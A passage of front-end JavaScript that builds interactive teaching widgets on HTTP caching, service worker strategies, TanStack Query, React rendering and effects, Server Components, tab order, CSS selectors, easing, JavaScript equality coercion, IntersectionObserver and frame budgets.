  const sl=document.createElement('label');sl.className='lbl';sl.innerHTML='Time since cached: <b id="hc-t">30 s</b><input type="range" min="0" max="300" step="5" value="30">';b.appendChild(sl);
  sl.querySelector('input').oninput=e=>{s.t=+e.target.value;draw()};
  const out=document.createElement('div');b.appendChild(out);
  const draw=()=>{b.querySelector('#hc-t').textContent=s.t+' s';const age=s.t;let steps=[],res,net,cls;
    const maxAge=s.cc==='immutable'?31536000:s.cc==='no-cache'||s.cc==='no-store'?0:60;
    if(s.cc==='no-store'){steps=['No copy was stored.','Full request to the server.'];res='200 OK, full download';net='Full body';cls='bad';}
    else if(age<maxAge){steps=[`Age ${age}s < max-age ${maxAge>60?'1 year':maxAge+'s'}: fresh.`,'No request sent at all.'];res='Served from disk cache';net='0 bytes';cls='ok';}
    else if(s.cc==='swr'&&age<maxAge+120){steps=[`Age ${age}s is past max-age 60s but inside the 120s stale-while-revalidate window.`,'The stale copy is returned instantly.','A background request revalidates and updates the cache for next time.'];res='Stale served instantly, refreshed in background';net='Background request';cls='acc';}
    else if(s.etag){steps=[s.cc==='no-cache'?'no-cache: must revalidate before every use.':`Age ${age}s ≥ max-age: stale.`,'Conditional request: If-None-Match: "v42"'].concat(s.changed?['The ETag no longer matches.']:['The ETag still matches.']);res=s.changed?'200 OK with the new body':'304 Not Modified, cached body reused';net=s.changed?'Full body':'Headers only';cls=s.changed?'bad':'ok';}
    else{steps=[s.cc==='no-cache'?'no-cache: must revalidate.':'Stale.','No validator to send, so a full request is needed.'];res='200 OK, full download';net='Full body';cls='bad';}
    out.innerHTML=`<div class="metric"><div><span>Outcome</span><b style="font-size:16px;white-space:normal">${res}</b></div><div><span>Network</span><b style="font-size:16px">${net}</b></div></div><div class="seq">${steps.map((x,i)=>`<div><b>step ${i+1}</b><span>${esc(x)}</span></div>`).join('')}</div>`;};
  draw();
};

VIZ.swstrat=el=>{
  const b=hd(el,'Service worker strategies','Choose a strategy, the network condition and whether the cache already has a copy.');
  const s={st:'swr',net:'online',cached:true};
  segs(b,'Strategy',[['cache','Cache first'],['network','Network first'],['swr','Stale-while-revalidate'],['netonly','Network only'],['cacheonly','Cache only']],s.st,v=>{s.st=v;draw()});
  segs(b,'Network',[['online','Fast'],['slow','Slow 3G'],['offline','Offline']],s.net,v=>{s.net=v;draw()});
  segs(b,'Cache',[['1','Has a copy'],['0','Empty']],'1',v=>{s.cached=v==='1';draw()});
  const out=document.createElement('div');b.appendChild(out);
  const NT={online:180,slow:2600,offline:null};
  const draw=()=>{const n=NT[s.net],c=s.cached;let shown,ms,upd,src,use;
    const net=()=>n==null?null:n;
    switch(s.st){case'cache':if(c){ms=8;src='cache';upd=false;}else if(n!=null){ms=n;src='network';upd=true;}else{ms=null;}use='Hashed static assets, fonts, the app shell.';break;
      case'network':if(n!=null){ms=n;src='network';upd=true;}else if(c){ms=8;src='cache (fallback)';upd=false;}else ms=null;use='HTML and API data where freshness matters but offline should still work.';break;
      case'swr':if(c){ms=8;src='cache';upd=n!=null;}else if(n!=null){ms=n;src='network';upd=true;}else ms=null;use='Avatars, feeds, non-critical API data: fast now, fresh next time.';break;
      case'netonly':ms=net();src='network';upd=false;use='Analytics beacons, payments, anything that must never be stale.';break;
      case'cacheonly':ms=c?8:null;src='cache';upd=false;use='Precached files during install, nothing else.';}
    const W=Math.max(ms||0,n||0,400);
    out.innerHTML=`<div class="lane"><span>Network</span><div class="track">${n!=null&&s.st!=='cacheonly'&&!(s.st==='cache'&&c)?`<div class="seg" style="left:0;width:${n/W*100}%;background:var(--c1);opacity:${src==='network'?1:.45}"></div>`:''}</div></div><div class="lane"><span>Cache</span><div class="track">${c&&s.st!=='netonly'?`<div class="seg" style="left:0;width:${Math.max(1.5,8/W*100)}%;background:var(--c2)"></div>`:''}</div></div><div class="metric"><div><span>User sees content after</span><b style="color:${ms==null?'var(--bad)':ms<50?'var(--ok)':'var(--ink)'}">${ms==null?'Error':ms+' ms'}</b></div><div><span>Served from</span><b style="font-size:16px">${ms==null?'nothing':src}</b></div><div><span>Cache updated</span><b style="font-size:16px">${upd?'yes':'no'}</b></div></div><div class="step-note"><b>Best for:</b> ${esc(use)}</div>`;};
  draw();
};

VIZ.rq=el=>{
  const b=hd(el,'TanStack Query: staleTime vs gcTime','A component mounts at 0 min and fetches. It unmounts at 1 min, and remounts later. Adjust the settings.');
  const s={stale:0,gc:5,re:3};
  const mk=(k,l,mn,mx,st,f)=>{const d=document.createElement('label');d.className='lbl';d.innerHTML=`${l}: <b>${f(s[k])}</b><input type="range" min="${mn}" max="${mx}" step="${st}" value="${s[k]}">`;d.querySelector('input').oninput=e=>{s[k]=+e.target.value;d.querySelector('b').textContent=f(s[k]);draw()};return d;};
  const g=document.createElement('div');g.style.cssText='display:grid;grid-template-columns:repeat(auto-fit,minmax(180px,1fr));gap:4px 18px';
  const fm=v=>v===0?'0 (default)':v+' min';
  g.appendChild(mk('stale','staleTime',0,10,.5,fm));g.appendChild(mk('gc','gcTime',0,10,.5,v=>v+' min'+(v===5?' (default)':'')));g.appendChild(mk('re','Remount at',1.5,12,.5,v=>v+' min'));
  b.appendChild(g);const out=document.createElement('div');b.appendChild(out);
  const draw=()=>{const T=12,p=v=>Math.min(100,v/T*100);const gcEnd=1+s.gc;const gone=s.re>gcEnd;const stale=s.re>=s.stale;
    let res,cls;if(gone){res='The cache entry was garbage-collected at '+gcEnd+' min. Remount shows a loading state and does a fresh fetch.';cls='bad';}
    else if(stale){res='Cached data shows instantly, and because it’s stale a background refetch starts (isFetching true, isLoading false).';cls='acc';}
    else{res='Cached data shows instantly and is still fresh, so no request is made.';cls='ok';}
    out.innerHTML=`<div class="lane"><span>Fresh</span><div class="track"><div class="seg" style="left:0;width:${p(s.stale)}%;background:var(--c2)"></div></div></div><div class="lane"><span>In cache</span><div class="track"><div class="seg" style="left:0;width:${p(gcEnd)}%;background:var(--c1);opacity:.75"></div><div class="mark" style="left:${p(1)}%;border-color:var(--mute)"></div></div></div><div class="lane"><span>Remount</span><div class="track"><div class="mark" style="left:calc(${p(s.re)}% - 2px);border-left:4px solid var(--acc)"></div></div></div><div class="lane"><span></span><div style="flex:1;display:flex;justify-content:space-between;font-size:12.5px;color:var(--mute)" class="mono"><span>0</span><span>3</span><span>6</span><span>9</span><span>12 min</span></div></div><div class="step-note" style="border-left-color:var(--${cls==='ok'?'ok':cls==='bad'?'bad':'acc2'})">${esc(res)}</div>`;};
  draw();
};

VIZ.phases=el=>{
  const b=hd(el,'One click, five phases','A Counter shows "Clicked 0 times". The user clicks. Step through what React does.');
  const ST=['Trigger','Render','Reconcile','Commit','Effects'];
  const S=[[0,0,'setCount(1) is called in the click handler. React queues the update and batches it with any others from the same event.',['onClick → setCount(1)','update queued on Counter fiber']],
    [1,0,'React calls Counter() again with count = 1 and gets new elements back. This phase is pure and can be interrupted in concurrent mode. No DOM has been touched yet.',['Counter() → <button>Clicked 1 times</button>','children compared next']],
    [2,0,'The new elements are diffed against the current fiber tree. Same type (button), so the node is kept; only one text child differs.',['button: same type → keep DOM node','text "0" → "1": mark update']],
    [3,1,'React applies the minimal mutation synchronously, then runs useLayoutEffect callbacks. The browser hasn’t painted yet.',['DOM: textNode.nodeValue = "1"','useLayoutEffect(...) runs','browser paints']],
    [4,1,'After paint, React runs useEffect cleanups from the previous render, then the new effects. Perfect for subscriptions and logging, not for visual measurement.',['cleanup of previous useEffect','useEffect(...) runs']]];
  stepper(b,S.length,(i,st)=>{const s=S[i];st.innerHTML=`<div class="flow">${ST.map((x,j)=>`<div class="chip${j===i?' hot':j<i?'':' off'}" style="min-width:96px;text-align:center">${x}</div>${j<4?'<span class="arw">→</span>':''}`).join('')}</div><div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(220px,1fr));gap:14px;margin-top:14px"><div style="background:var(--soft);border-radius:12px;padding:16px;display:grid;place-items:center;min-height:120px"><span class="lbl">On screen</span><span style="border:1px solid var(--line);background:var(--panel);border-radius:9px;padding:10px 16px;font-weight:600">Clicked ${s[1]} times</span></div><div class="seq" style="margin:0">${s[3].map(x=>`<div><span class="mono" style="font-size:13px">${esc(x)}</span></div>`).join('')}</div></div><div class="step-note">${esc(s[2])}</div>`;});
};

VIZ.keys=el=>{
  const b=hd(el,'Keys decide where state goes','Each row has a real input whose text is kept as state, matched by key. Type in a box, then add an item at the top or reverse the list.');
  let mode='index';const base=[{id:'a1',name:'Mango'},{id:'b2',name:'Neem'},{id:'c3',name:'Tulsi'}];let items=base.slice();let state={};let nid=4;
  const reset=()=>{items=base.slice();state={};items.forEach((it,i)=>{state[mode==='index'?i:it.id]='note about '+it.name;});};
  segs(b,'key =',[['index','index'],['id','item.id']],mode,v=>{mode=v;reset();draw()});
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<button class="btn" data-a="add">Add item at top</button><button class="btn" data-a="rev">Reverse</button><button class="btn" data-a="del">Delete first</button><button class="btn" data-a="reset">Reset</button>';b.appendChild(c);
  const list=document.createElement('div');b.appendChild(list);const note=document.createElement('div');note.className='step-note';b.appendChild(note);
  const NAMES=['Peepal','Banyan','Ashoka','Jamun','Kadam'];
  const draw=()=>{let bad=0;list.innerHTML=items.map((it,i)=>{const k=mode==='index'?i:it.id;const v=state[k]||'';const mis=v&&!v.includes(it.name);if(mis)bad++;return `<div class="lane"><span class="mono" style="font-size:12.5px">key=${esc(String(k))}</span><div style="flex:1;display:flex;gap:10px;align-items:center;flex-wrap:wrap"><b style="width:80px">${esc(it.name)}</b><input type="text" data-k="${esc(String(k))}" value="${esc(v)}" style="flex:1;min-width:150px;${mis?'border-color:var(--bad)':''}" aria-label="Note for ${esc(it.name)}">${mis?'<span class="badge bad">wrong row</span>':''}</div></div>`}).join('');
    note.textContent=bad?`${bad} input${bad>1?'s show':' shows'} another item’s note. With index keys, state stays at a position while the items move underneath it.`:mode==='index'?'Looks fine until the order changes. Try adding an item at the top.':'Stable IDs: state moves with its item through any reorder, insert or delete.';};
  list.oninput=e=>{const k=e.target.dataset.k;if(k!=null)state[k]=e.target.value;};
  c.onclick=e=>{const a=e.target.closest('button');if(!a)return;const k=a.dataset.a;
    if(k==='add'){const n=NAMES[(nid-4)%NAMES.length];items=[{id:'n'+nid++,name:n}].concat(items);}
    else if(k==='rev')items=items.slice().reverse();else if(k==='del')items=items.slice(1);else reset();draw();};
  reset();draw();
};

VIZ.rerender=el=>{
  const b=hd(el,'Who re-renders?','Trigger a state update, then toggle React.memo and an inline prop. Flashing nodes re-rendered; the counter shows how many times.');
  const T={id:'App',kids:[{id:'Header',kids:[]},{id:'Main',kids:[{id:'List',memo:false,kids:[{id:'Item 1',kids:[]},{id:'Item 2',kids:[]},{id:'Item 3',kids:[]}]},{id:'Sidebar',memo:false,kids:[]}]}]};
  const cnt={};let inline=false;const find=(n,id)=>n.id===id?n:n.kids.map(k=>find(k,id)).find(Boolean);
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<button class="btn pri" data-u="App">setState in App</button><button class="btn pri" data-u="List">setState in List</button><button class="btn pri" data-u="Item 2">setState in Item 2</button><button class="btn" data-a="reset">Reset counts</button>';b.appendChild(c);
  const t=document.createElement('div');t.className='ctrls';t.innerHTML='<label class="toggle"><input type="checkbox" data-m="List"> memo(List)</label><label class="toggle"><input type="checkbox" data-m="Sidebar"> memo(Sidebar)</label><label class="toggle"><input type="checkbox" data-i="1"> Main passes style={{…}} to List</label>';b.appendChild(t);
  const tree=document.createElement('ul');tree.className='tree';b.appendChild(tree);const note=document.createElement('div');note.className='step-note';b.appendChild(note);
  const draw=hot=>{const li=n=>`<li><span class="node${hot&&hot.has(n.id)?' flash':''}" style="${hot&&hot.has(n.id)?'border-color:var(--c4)':''}">${n.memo?'memo(':''}${n.id}${n.memo?')':''} <span style="color:var(--mute);font-size:12px">· ${cnt[n.id]||0}</span></span>${n.kids.length?'<ul>'+n.kids.map(li).join('')+'</ul>':''}</li>`;tree.innerHTML=li(T);};
  const run=id=>{const hot=new Set();const walk=(n,root)=>{if(!root&&n.memo&&!(n.id==='List'&&inline))return;hot.add(n.id);cnt[n.id]=(cnt[n.id]||0)+1;n.kids.forEach(k=>walk(k,false));};walk(find(T,id),true);draw(hot);
    const skipped=['List','Sidebar'].filter(x=>find(T,x).memo&&!hot.has(x));
    note.textContent=`${hot.size} component${hot.size>1?'s':''} re-rendered.`+(id==='App'&&!skipped.length?' Every descendant re-renders by default, whether or not its props changed.':'')+(skipped.length?` ${skipped.join(' and ')} skipped thanks to memo, and so did ${skipped.length>1?'their':'its'} subtree.`:'')+(inline&&find(T,'List').memo&&hot.has('List')&&id!=='List'?' memo(List) was defeated: the inline style object is a new reference on every render.':'')+(id==='Item 2'?' State updates only re-render the owner and below; parents and siblings are untouched.':'');};
  c.onclick=e=>{const x=e.target.closest('button');if(!x)return;if(x.dataset.u)run(x.dataset.u);else{for(const k in cnt)delete cnt[k];draw();note.textContent='Counts reset.';}};
  t.onchange=e=>{if(e.target.dataset.m)find(T,e.target.dataset.m).memo=e.target.checked;else inline=e.target.checked;draw();};
  draw();note.textContent='Click a setState button.';
};

VIZ.effects=el=>{
  const b=hd(el,'Effect timing: the exact order','Parent renders Child. Both use useLayoutEffect and useEffect with cleanups. Pick a lifecycle event.');
  let strict=false;
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<label class="toggle"><input type="checkbox"> Strict Mode (development)</label>';b.appendChild(c);
  c.querySelector('input').onchange=e=>{strict=e.target.checked;show(cur)};
  const tag={render:['c1','render'],dom:['c4','commit'],paint:['c2','paint'],layout:['c3','layout'],effect:['c2','effect'],clean:['c4','cleanup']};
  const L={mount:[['render','Parent renders'],['render','Child renders'],['dom','DOM nodes inserted, refs attached'],['layout','Child useLayoutEffect'],['layout','Parent useLayoutEffect'],['paint','Browser paints'],['effect','Child useEffect'],['effect','Parent useEffect']],
    update:[['render','Parent renders (deps changed)'],['render','Child renders'],['dom','DOM mutations applied'],['clean','Child layout cleanup'],['clean','Parent layout cleanup'],['layout','Child useLayoutEffect'],['layout','Parent useLayoutEffect'],['paint','Browser paints'],['clean','Child effect cleanup'],['clean','Parent effect cleanup'],['effect','Child useEffect'],['effect','Parent useEffect']],
    unmount:[['clean','Parent layout cleanup'],['clean','Child layout cleanup'],['dom','DOM nodes removed'],['clean','Parent effect cleanup'],['clean','Child effect cleanup']]};
  const list=document.createElement('div');list.className='seq';const note=document.createElement('div');note.className='step-note';let cur='mount';
  const show=k=>{cur=k;let rows=L[k].slice();if(strict&&k==='mount')rows=rows.concat([['clean','Strict Mode: simulated unmount, all cleanups run'],['layout','Layout effects run again'],['effect','Effects run again']]);
    list.innerHTML=rows.map((r,i)=>`<div style="animation-delay:${i*40}ms"><b style="color:var(--${tag[r[0]][0]})">${tag[r[0]][1]}</b><span>${esc(r[1])}</span></div>`).join('');
    note.textContent=k==='mount'?(strict?'Strict Mode mounts, unmounts and remounts to prove your cleanups work. If a subscription doubles, a cleanup is missing.':'Children’s effects run before their parent’s: effects fire bottom-up, after the whole tree has committed.'):k==='update'?'Before re-running an effect, React runs the cleanup from the previous render, which saw the previous props and state.':'On unmount only cleanups run. Clear timers, abort fetches and remove listeners here.';};
  segs(b,'Event',[['mount','Mount'],['update','Update'],['unmount','Unmount']],'mount',show);
  b.appendChild(list);b.appendChild(note);show('mount');
};

VIZ.rsc=el=>{
  const b=hd(el,'Where you draw the ’use client’ boundary matters','A product page. Compare putting the directive at the page level vs only on the interactive leaves.');
  const T={page:[['layout.tsx','server'],['page.tsx','client'],['ProductInfo','client'],['Reviews','client'],['AddToCart','client'],['SearchBox','client']],leaf:[['layout.tsx','server'],['page.tsx','server'],['ProductInfo','server'],['Reviews','server'],['AddToCart','client'],['SearchBox','client']]};
  const JS={page:[100,'All six components plus their dependencies (date formatting, markdown renderer) ship and hydrate.'],leaf:[22,'Only the two interactive leaves ship JS. The rest arrives as rendered output in the RSC payload. Data is fetched on the server next to the components that need it.']};
  const out=document.createElement('div');
  const draw=k=>{out.innerHTML=`<div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:8px;margin-bottom:12px">${T[k].map(x=>`<div class="chip${x[1]==='client'?' acc':''}"><b class="mono" style="font-size:13px">${x[0]}</b><small>${x[1]==='client'?'Client Component':'Server Component'}</small></div>`).join('')}</div><div class="lane"><span>Client JS</span><div class="track"><div class="seg" style="left:0;width:${JS[k][0]}%;background:var(--c3)"></div></div><span class="mono" style="width:44px;text-align:right">${JS[k][0]}%</span></div><div class="step-note">${esc(JS[k][1])} Relative sizes are illustrative.</div>`;};
  segs(b,'"use client" at',[['page','page.tsx'],['leaf','interactive leaves only']],'page',draw);
  b.appendChild(out);draw('page');
  const lg=document.createElement('div');lg.className='legend';lg.style.color='var(--mute)';lg.innerHTML='<span><i style="border-color:var(--line)"></i>Server: runs only on the server, zero JS</span><span><i style="border-color:var(--acc)"></i>Client: SSR + hydrated in the browser</span>';b.appendChild(lg);
};
VIZ.focusorder=el=>{
  const b=hd(el,'Tab order playground','Change each element’s tabindex, then press "Tab" to see where focus goes. A div is not focusable by default.');
  const E=[{n:'Logo link',f:true,t:'default'},{n:'Search input',f:true,t:'default'},{n:'div card',f:false,t:'default'},{n:'Menu button',f:true,t:'default'},{n:'Footer link',f:true,t:'default'}];
  const OPT=['default','0','-1','1','2'];let cur=-1;
  const grid=document.createElement('div');grid.style.cssText='display:grid;grid-template-columns:repeat(auto-fit,minmax(140px,1fr));gap:10px';
  const note=document.createElement('div');note.className='step-note';
  const order=()=>{const list=E.map((e,i)=>({i,ti:e.t==='default'?(e.f?0:null):+e.t})).filter(x=>x.ti!==null&&x.ti>=0);
    const pos=list.filter(x=>x.ti>0).sort((a,c)=>a.ti-c.ti||a.i-c.i),zero=list.filter(x=>x.ti===0);return pos.concat(zero).map(x=>x.i);};
  const draw=()=>{const o=order();
    grid.innerHTML=E.map((e,i)=>{const p=o.indexOf(i);return `<div style="border:2px solid ${o[cur]===i?'var(--acc)':'var(--line)'};border-radius:12px;padding:10px;background:${o[cur]===i?'color-mix(in srgb,var(--acc) 10%,var(--panel))':'var(--soft)'}"><div style="display:flex;justify-content:space-between;gap:6px"><b style="font-size:14px">${e.n}</b><span class="badge ${p<0?'bad':'acc'}">${p<0?'skipped':'#'+(p+1)}</span></div><label class="lbl" style="display:block;margin-top:8px">tabindex <select data-i="${i}" style="font:14px inherit;padding:4px;border-radius:6px;border:1px solid var(--line);background:var(--bg);color:var(--ink)">${OPT.map(x=>`<option${x===e.t?' selected':''}>${x}</option>`).join('')}</select></label></div>`}).join('');
    const pos=E.some(e=>+e.t>0);note.textContent=pos?'Positive tabindex values jump to the front of the order, ahead of everything else in the DOM. On a real page that means focus leaps around unpredictably. Avoid them.':E[2].t==='0'?'tabindex="0" makes the div focusable in DOM order. If it’s interactive, it also needs a role and keyboard handlers. Prefer a real button.':E.some(e=>e.t==='-1')?'tabindex="-1" elements are skipped by Tab but can still receive focus from el.focus().':'Natural order follows the DOM. Keep the DOM order matching the visual order.';};
  grid.onchange=e=>{const s=e.target.closest('select');if(!s)return;E[+s.dataset.i].t=s.value;cur=-1;draw();};
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<button class="btn pri" data-a="tab">Tab</button><button class="btn" data-a="stab">Shift + Tab</button><button class="btn" data-a="auto">Auto-play Tab</button><button class="btn" data-a="reset">Reset</button>';let at=null;
  c.onclick=e=>{const a=e.target.closest('button');if(!a)return;const o=order();if(!o.length)return;if(a.dataset.a==='auto'){clearInterval(at);cur=-1;let k=0;at=setInterval(()=>{if(k>=o.length||!document.body.contains(c)){clearInterval(at);return;}cur=k++;draw();},800);return;}clearInterval(at);if(a.dataset.a==='tab')cur=(cur+1)%o.length;else if(a.dataset.a==='stab')cur=(cur-1+o.length)%o.length;else{E.forEach(x=>x.t='default');cur=-1;}draw();};
  b.appendChild(c);b.appendChild(grid);b.appendChild(note);draw();
};

VIZ.nthchild=el=>{
  const b=hd(el,':nth-child formula tester','The browser itself evaluates the selector against 12 items. Try An+B formulas.');
  b.innerHTML=`<div class="ctrls" style="flex-wrap:nowrap"><span class="mono" style="white-space:nowrap">li:<select id="nc-k" style="font:15px 'JetBrains Mono';padding:6px;border-radius:8px;border:1px solid var(--line);background:var(--bg);color:var(--ink)"><option>nth-child</option><option>nth-last-child</option><option>nth-of-type</option></select>(</span><input type="text" id="nc-f" value="2n+1" aria-label="Formula"><span class="mono">)</span></div><div class="ctrls"><span class="lbl">Presets</span>${['odd','even','3n','3n+1','-n+3','n+5','4'].map(p=>`<button class="btn" data-p="${p}">${p}</button>`).join('')}</div><ul id="nc-l" style="list-style:none;padding:0;margin:0;display:grid;grid-template-columns:repeat(6,minmax(0,1fr));gap:8px"></ul><div class="step-note" id="nc-n"></div>`;
  const ul=b.querySelector('#nc-l');ul.innerHTML=Array.from({length:12},(x,i)=>`<li style="border:1px solid var(--line);border-radius:10px;padding:12px 0;text-align:center;font:600 15px 'JetBrains Mono';transition:background .2s">${i+1}</li>`).join('');
  const run=()=>{const f=b.querySelector('#nc-f').value.trim(),k=b.querySelector('#nc-k').value;let hits=[],err=false;
    [...ul.children].forEach((li,i)=>{let m=false;try{m=li.matches(':'+k+'('+f+')')}catch(e){err=true}if(m)hits.push(i+1);li.style.background=m?'var(--c2)':'var(--soft)';li.style.color=m?'#fff':'var(--ink)';});
    b.querySelector('#nc-n').textContent=err?'That isn’t a valid An+B expression.':`Matches ${hits.length?hits.join(', '):'nothing'}. `+(/^-n/.test(f)?'-n+B selects the first B items.':/^n\+/.test(f)?'n+B selects item B onward.':k==='nth-last-child'?'Counting starts from the end.':'n counts 0, 1, 2…, and A·n+B must be a positive position.');};
  b.oninput=run;b.onchange=run;b.onclick=e=>{const t=e.target.closest('[data-p]');if(t){b.querySelector('#nc-f').value=t.dataset.p;run();}};run();
};

VIZ.easing=el=>{
  const b=hd(el,'Easing curves side by side','Press Play. Every ball takes the same time; only the timing function differs.');
  const E=[['linear','linear'],['ease','ease'],['ease-in','ease-in'],['ease-out','ease-out'],['ease-in-out','ease-in-out'],['overshoot','cubic-bezier(.34,1.56,.64,1)']];
  let dur=800,on=false;
  const c=document.createElement('div');c.className='ctrls';c.innerHTML=`<button class="btn pri" id="ea-p">Play</button><label class="lbl" style="flex:1;min-width:200px">Duration <b id="ea-d">800ms</b><input type="range" min="150" max="2000" step="50" value="800"></label>`;b.appendChild(c);
  const tr=document.createElement('div');b.appendChild(tr);
  tr.innerHTML=E.map(e=>`<div class="lane"><span class="mono" style="font-size:12.5px">${e[0]}</span><div class="track" style="height:30px;overflow:visible"><div class="ball" style="position:absolute;top:3px;left:0;width:24px;height:24px;border-radius:50%;background:${e[0]==='ease-out'?'var(--acc)':'var(--c1)'};transition-property:transform;transition-timing-function:${e[1]}"></div></div></div>`).join('');
  const play=()=>{on=!on;tr.querySelectorAll('.track').forEach(t=>{const d=t.clientWidth-24;const ball=t.firstElementChild;ball.style.transitionDuration=dur+'ms';ball.style.transform=on?`translateX(${d}px)`:'translateX(0)';});};
  c.querySelector('#ea-p').onclick=play;
  c.querySelector('input').oninput=e=>{dur=+e.target.value;c.querySelector('#ea-d').textContent=dur+'ms';};
  const n=document.createElement('div');n.className='step-note';n.textContent='Watch the ends: ease-out arrives gently, which is why it suits elements entering. ease-in feels sluggish at the start and abrupt at the end, so keep it for exits. The overshoot curve gives a springy feel.';b.appendChild(n);
};

VIZ.coercion=el=>{
  const b=hd(el,'Equality and coercion lab','Pick two values. The results are computed by your browser’s JavaScript engine.');
  const V=[['0',()=>0],['"0"',()=>'0'],['""',()=>''],['"1"',()=>'1'],['1',()=>1],['true',()=>true],['false',()=>false],['null',()=>null],['undefined',()=>undefined],['NaN',()=>NaN],['[]',()=>[]],['[0]',()=>[0]],['{}',()=>({})],['" "',()=>' ']];
  let A='[]',B='false';
  const pick=(lbl,cur,on)=>{const d=document.createElement('div');d.className='ctrls';d.innerHTML=`<span class="lbl" style="width:22px">${lbl}</span>`+V.map(v=>`<button class="btn mono" style="min-width:52px;font-size:13.5px" data-v='${esc(v[0])}' aria-pressed="${v[0]===cur}">${esc(v[0])}</button>`).join('');d.onclick=e=>{const t=e.target.closest('button');if(!t)return;d.querySelectorAll('button').forEach(x=>x.setAttribute('aria-pressed',x===t));on(t.dataset.v);};return d;};
  b.appendChild(pick('a',A,v=>{A=v;draw()}));b.appendChild(pick('b',B,v=>{B=v;draw()}));
  const out=document.createElement('div');b.appendChild(out);
  const ty=x=>x===null?'null':Array.isArray(x)?'array':typeof x;
  const prim=x=>{if(x===null||typeof x!=='object')return x;return String(x);};
  const explain=(a,c)=>{const ta=ty(a),tc=ty(c);const s=[];
    if(ta===tc||(typeof a===typeof c&&a!==null&&c!==null))s.push('Same type, so == behaves like ===. Objects compare by reference.');
    else if((a==null)&&(c==null))s.push('null and undefined are loosely equal to each other, and to nothing else.');
    else if(a==null||c==null)s.push('null and undefined are only == to each other. No conversion happens.');
    else{let x=a,y=c;
      if(typeof x==='boolean'){s.push(`Boolean ${x} → number ${+x}`);x=+x;}
      if(typeof y==='boolean'){s.push(`Boolean ${y} → number ${+y}`);y=+y;}
      if(typeof x==='object'){const p=prim(x);s.push(`Object ${JSON.stringify(x)} → primitive "${p}" (via toString)`);x=p;}
      if(typeof y==='object'){const p=prim(y);s.push(`Object ${JSON.stringify(y)} → primitive "${p}" (via toString)`);y=p;}
      if(typeof x==='string'&&typeof y==='number'){s.push(`String "${x}" → number ${Number(x)}`);x=Number(x);}
      if(typeof y==='string'&&typeof x==='number'){s.push(`String "${y}" → number ${Number(y)}`);y=Number(y);}
      s.push(`Compare ${typeof x==='string'?'"'+x+'"':String(x)} with ${typeof y==='string'?'"'+y+'"':String(y)}`);}
    return s;};
  const show=v=>{try{return typeof v==='string'?'"'+v+'"':Array.isArray(v)?JSON.stringify(v):typeof v==='object'&&v?JSON.stringify(v):String(v)}catch(e){return String(v)}};
  const draw=()=>{const a=V.find(v=>v[0]===A)[1](),c=V.find(v=>v[0]===B)[1]();const Y=x=>`<b style="color:${x?'var(--ok)':'var(--bad)'}">${x}</b>`;let plus;try{plus=a+c}catch(e){plus='TypeError'}
    out.innerHTML=`<div class="metric"><div><span>a == b</span>${Y(a==c)}</div><div><span>a === b</span>${Y(a===c)}</div><div><span>Object.is(a, b)</span>${Y(Object.is(a,c))}</div><div><span>a + b</span><b class="mono" style="font-size:16px">${esc(show(plus))}</b></div><div><span>Boolean(a), Boolean(b)</span><b class="mono" style="font-size:16px">${!!a}, ${!!c}</b></div></div><div class="seq">${explain(a,c).map((x,i)=>`<div><b>== step ${i+1}</b><span class="mono" style="font-size:13px">${esc(x)}</span></div>`).join('')}</div>`;};
  draw();
};

VIZ.io=el=>{
  const b=hd(el,'IntersectionObserver, live','Scroll inside the box. A real observer reports how much of the pink target is visible.');
  let rm='0px';
  segs(b,'rootMargin',[['0px','0px'],['100px','100px (load early)'],['-40px','-40px (well inside)']],rm,v=>{rm=v;setup();});
  const wrap=document.createElement('div');wrap.style.cssText='display:grid;grid-template-columns:minmax(0,1.3fr) minmax(0,1fr);gap:14px;align-items:start';
  wrap.innerHTML=`<div id="io-root" style="height:240px;overflow-y:auto;border:1px solid var(--line);border-radius:12px;background:var(--soft);padding:12px"><p class="lbl">Scroll down ↓</p><div style="height:320px"></div><div id="io-t" style="height:110px;border-radius:10px;background:var(--c3);color:#fff;display:grid;place-items:center;font:600 14px 'JetBrains Mono'">target</div><div style="height:320px"></div></div><div><div class="metric" style="grid-template-columns:1fr"><div><span>isIntersecting</span><b id="io-i">false</b></div><div><span>intersectionRatio</span><b id="io-r">0.00</b></div></div><div class="track" style="height:14px"><div id="io-b" class="seg" style="left:0;width:0;background:var(--c2)"></div></div><div class="seq" id="io-log" style="max-height:120px;overflow:auto"></div></div>`;
  b.appendChild(wrap);
  const mq=window.matchMedia('(max-width:600px)');const lay=()=>{wrap.style.gridTemplateColumns=mq.matches?'minmax(0,1fr)':'minmax(0,1.3fr) minmax(0,1fr)'};lay();
  let obs;const root=wrap.querySelector('#io-root'),t=wrap.querySelector('#io-t'),log=wrap.querySelector('#io-log');
  const setup=()=>{if(obs)obs.disconnect();log.innerHTML='';
    obs=new IntersectionObserver(es=>{es.forEach(e=>{wrap.querySelector('#io-i').textContent=e.isIntersecting;wrap.querySelector('#io-i').style.color=e.isIntersecting?'var(--ok)':'var(--ink)';wrap.querySelector('#io-r').textContent=e.intersectionRatio.toFixed(2);wrap.querySelector('#io-b').style.width=(e.intersectionRatio*100)+'%';
      log.insertAdjacentHTML('afterbegin',`<div><b>callback</b><span class="mono" style="font-size:12.5px">ratio ${e.intersectionRatio.toFixed(2)}</span></div>`);while(log.children.length>6)log.lastChild.remove();});},{root,rootMargin:rm,threshold:[0,.25,.5,.75,1]});obs.observe(t);};
  setup();
  const n=document.createElement('div');n.className='step-note';n.textContent='The callback only fires when a threshold (0, 0.25, 0.5, 0.75, 1) is crossed, not on every scroll pixel. A positive rootMargin triggers before the target is visible, which is ideal for preloading images or the next page of an infinite list.';b.appendChild(n);
};

VIZ.frame=el=>{
  const b=hd(el,'The frame budget','Drag the JavaScript work per frame. Each bar is one frame; the dashed line is the deadline.');
  let js=6,hz=60;
  segs(b,'Display',[['60','60 Hz (16.7 ms)'],['120','120 Hz (8.3 ms)']],'60',v=>{hz=+v;draw()});
  const s=document.createElement('label');s.className='lbl';s.innerHTML='JS per frame: <b id="fr-j">6 ms</b><input type="range" min="0" max="40" step="1" value="6">';b.appendChild(s);
  s.querySelector('input').oninput=e=>{js=+e.target.value;draw()};
  const out=document.createElement('div');b.appendChild(out);
